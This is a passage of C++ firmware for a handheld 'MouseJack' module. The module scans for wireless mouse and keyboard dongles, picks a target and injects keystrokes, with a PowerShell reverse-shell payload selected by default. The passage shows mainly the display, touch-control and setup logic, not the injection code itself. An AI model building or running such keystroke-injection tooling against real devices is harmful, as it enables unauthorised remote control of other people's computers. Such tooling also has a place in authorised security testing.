            mj->keystrokesSent, mj->keystrokesTotal, mj->packetsOk, mj->packetsFail);
    } else if (mj->keystrokesSent > 0) {
        tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
        tft.setCursor(10, y);
        tft.print("INJECTION COMPLETE");
        y += 12;
        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(10, y);
        tft.printf("TX:%d  OK:%d  FAIL:%d",
            mj->keystrokesSent, mj->packetsOk, mj->packetsFail);
    } else {
        if (mj->hasTarget) {
            tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
            tft.setCursor(10, y);
            tft.print("READY");
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
            tft.setCursor(10, y);
            tft.print("SCAN FOR TARGET");
        }
    }
}

// ── Draw all content (called on state changes only) ──────────────────────
static void drawMjContent() {
    drawMjTargetFrame();
    drawMjActionBtn();
    drawMjPayloadLine();
    drawMjStatus();
    drawMjSkulls();
}

// ── Setup ─────────────────────────────────────────────────────────────────
void setup() {
    mjExitRequested = false;
    mjUiDrawn = false;
    mjLastDisplay = 0;
    mjSkullFrame = 0;

    // Allocate state on heap
    if (mj) { free(mj); mj = nullptr; }
    mj = (MjState*)calloc(1, sizeof(MjState));
    if (!mj) {
        tft.fillScreen(TFT_BLACK);
        drawCenteredText(120, "HEAP ALLOC FAILED", HALEHOUND_HOTPINK, 2);
        return;
    }

    // Check if mouseJackerTarget has a valid address from Sniffer
    bool hasAddr = false;
    for (int i = 0; i < 5; i++) { if (mouseJackerTarget[i] != 0) { hasAddr = true; break; } }
    if (hasAddr) {
        memcpy(mj->targetAddr, mouseJackerTarget, 5);
        mj->hasTarget = true;
    }
    mj->selectedPayload = MJ_REVSHELL_PS;
    mj->targetChannel = (mouseJackerChannel > 0) ? mouseJackerChannel : 2;
    mj->deviceType = mouseJackerDeviceType;
    mj->testTime = 0;

    // Init scan state
    mjScanHandle = NULL;
    mjScanRunning = false;
    mjScanDone = false;
    mjScanFound = false;
    mjScanProgress = 0;

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();
    drawMjIconBar();
    drawMjHeader();
    drawMjContent();

    mjUiDrawn = true;

    #if CYD_DEBUG
    Serial.println("[MOUSEJACK] Setup complete");
    #endif
}

// ── Loop ──────────────────────────────────────────────────────────────────
void loop() {
    if (!mjUiDrawn) {
        touchButtonsUpdate();
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty) || buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
            mjExitRequested = true;
        }
        return;
    }

    touchButtonsUpdate();

    // Check if scan completed with a found device
    if (mjScanDone && mj->scanning) {
        mj->scanning = false;
        if (mjScanFound) {
            memcpy(mj->targetAddr, mjFoundAddr, 5);
            memcpy(mouseJackerTarget, mjFoundAddr, 5);
            mj->targetChannel = mjFoundChannel;
            mouseJackerChannel = mjFoundChannel;
            mj->deviceType = mjFoundType;
            mouseJackerDeviceType = mjFoundType;
            mj->hasTarget = true;
        }
        drawMjHeader();
        drawMjContent();
    }

    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        if (ty >= ICON_BAR_TOUCH_TOP && ty <= ICON_BAR_TOUCH_BOTTOM) {
            // [0] Back (x < 40)
            if (tx < 40) {
                if (mj->scanning) stopMjScan();
                if (mj->injecting) stopMjTask();
                mjExitRequested = true;
                return;
            }
            // [1] Scan (mjIconX[1] area)
            if (tx >= mjIconX[1] - 10 && tx < mjIconX[1] + 25) {
                waitForTouchRelease();
                delay(200);
                if (mj->scanning) {
                    stopMjScan();
                } else if (!mj->injecting) {
                    // Clear old target before scanning
                    memset(mj->targetAddr, 0, 5);
                    mj->hasTarget = false;
                    mj->deviceType = 0;
                    mj->testTime = 0;
                    mj->keystrokesSent = 0;
                    mj->packetsOk = 0;
                    mj->packetsFail = 0;
                    startMjScan();
                }
                drawMjHeader();
                drawMjContent();
                return;
            }
            // [2] Test keystroke (mjIconX[2] area)
            if (tx >= mjIconX[2] - 10 && tx < mjIconX[2] + 25) {
                waitForTouchRelease();
                delay(200);
                mjTestKey();
                drawMjContent();
                return;
            }
            // [3] Inject / Stop (mjIconX[3] area)
            if (tx >= mjIconX[3] - 10 && tx < mjIconX[3] + 25) {
                waitForTouchRelease();
                delay(200);
                if (mj->injecting) {
                    stopMjTask();
                    mj->injecting = false;
                } else if (mj->hasTarget && !mj->scanning) {
                    startMjTask();
                }
                drawMjHeader();
                drawMjContent();
                return;
            }
            // [4] Next payload (mjIconX[4] area)
            if (tx >= mjIconX[4] - 10 && tx < mjIconX[4] + 25) {
                waitForTouchRelease();
                delay(200);
                mj->selectedPayload = (mj->selectedPayload + 1) % MJ_PAYLOAD_COUNT;
                drawMjContent();
                return;
            }
        }
    }

    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        if (mj->scanning) stopMjScan();
        if (mj->injecting) stopMjTask();
        mjExitRequested = true;
        return;
    }

    // Update display — 5 Hz when active, 2 Hz idle (skulls only)
    unsigned long mjInterval = (mj && (mj->injecting || mj->scanning)) ? 200 : 500;
    if (millis() - mjLastDisplay >= mjInterval) {
        if (mj && (mj->injecting || mj->scanning)) {
            drawMjHeader();
            drawMjStatus();
        }
        // Test result flash — update target frame for 1.5s after test
        if (mj && mj->testTime > 0 && (millis() - mj->testTime < 1600)) {
            drawMjTargetFrame();
        }
        drawMjSkulls();
        mjLastDisplay = millis();
    }
}

bool isExitRequested() {
    return mjExitRequested;
}

void cleanup() {
    if (mj && mj->scanning) stopMjScan();
    if (mj && mj->injecting) stopMjTask();
    if (mj) { free(mj); mj = nullptr; }
    mjExitRequested = false;
    mjUiDrawn = false;
}

}  // namespace MouseJack
